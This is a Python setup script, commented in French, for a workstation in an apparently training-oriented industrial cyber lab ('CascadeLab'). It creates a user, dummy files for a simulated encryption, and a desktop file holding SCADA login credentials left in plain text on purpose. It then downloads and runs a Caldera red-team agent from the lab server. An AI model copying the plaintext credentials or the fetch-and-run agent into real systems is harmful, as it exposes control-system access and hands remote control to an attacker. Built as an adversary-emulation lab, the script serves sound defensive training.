"""Poste de travail de l'informatique communale (point d'entrée IT du lab).

Au démarrage (en root), crée l'utilisateur `employe` avec :
- ~/documents/ : fichiers de test, seuls fichiers que le faux chiffrement touche ;
- ~/Bureau/acces-scada.txt : identifiants de l'IHM SCADA laissés en clair
  (mauvaise pratique classique, ATT&CK T1552.001 « Credentials In Files »).
Puis lance l'agent Caldera (sandcat) sous `employe` si le serveur Caldera du lab
répond. Sans Caldera, le poste attend : l'attaque peut être rejouée sans lui
(`cascadelab cyber attaque --sans-caldera`).
"""

from __future__ import annotations

import os
import pwd
import subprocess
import time
import urllib.request
from pathlib import Path

CALDERA = os.environ.get("CALDERA_URL", "")
HOME = Path("/home/employe")


def preparer() -> None:
    try:
        pwd.getpwnam("employe")
    except KeyError:
        subprocess.run(["useradd", "-m", "-u", "1000", "-s", "/bin/sh", "employe"], check=True)
    docs = HOME / "documents"
    docs.mkdir(exist_ok=True)
    if not any(docs.iterdir()):
        for i in range(1, 21):
            (docs / f"rapport-{i:02d}.txt").write_text(
                f"Rapport de test n° {i} du lab CascadeLab (fichier factice).\n", encoding="utf-8"
            )
    bureau = HOME / "Bureau"
    bureau.mkdir(exist_ok=True)
    (bureau / "acces-scada.txt").write_text(
        "IHM SCADA (lab) : http://scada:8080\n"
        f"utilisateur : {os.environ['SCADA_UTILISATEUR']}\n"
        f"mot de passe : {os.environ['SCADA_MOT_DE_PASSE']}\n",
        encoding="utf-8",
    )
    subprocess.run(["chown", "-R", "employe:employe", str(HOME)], check=True)


def agent_caldera() -> None:
    """Télécharge et lance sandcat (méthode documentée par Caldera, plugin sandcat)."""
    agent = HOME / ".cache" / "agent"
    agent.parent.mkdir(exist_ok=True)
    req = urllib.request.Request(
        f"{CALDERA}/file/download",
        method="POST",
        headers={"file": "sandcat.go", "platform": "linux"},
    )
    while True:
        try:
            agent.write_bytes(urllib.request.urlopen(req, timeout=10).read())
            break
        except OSError:
            time.sleep(10)
    agent.chmod(0o755)
    os.chown(agent, 1000, 1000)
    os.setgid(1000)
    os.setuid(1000)
    os.chdir(HOME)
    os.environ["HOME"] = str(HOME)
    os.execv(str(agent), [str(agent), "-server", CALDERA, "-group", "red"])


if __name__ == "__main__":
    preparer()
    print("Poste IT prêt.", flush=True)
    if CALDERA:
        agent_caldera()
    while True:
        time.sleep(3600)
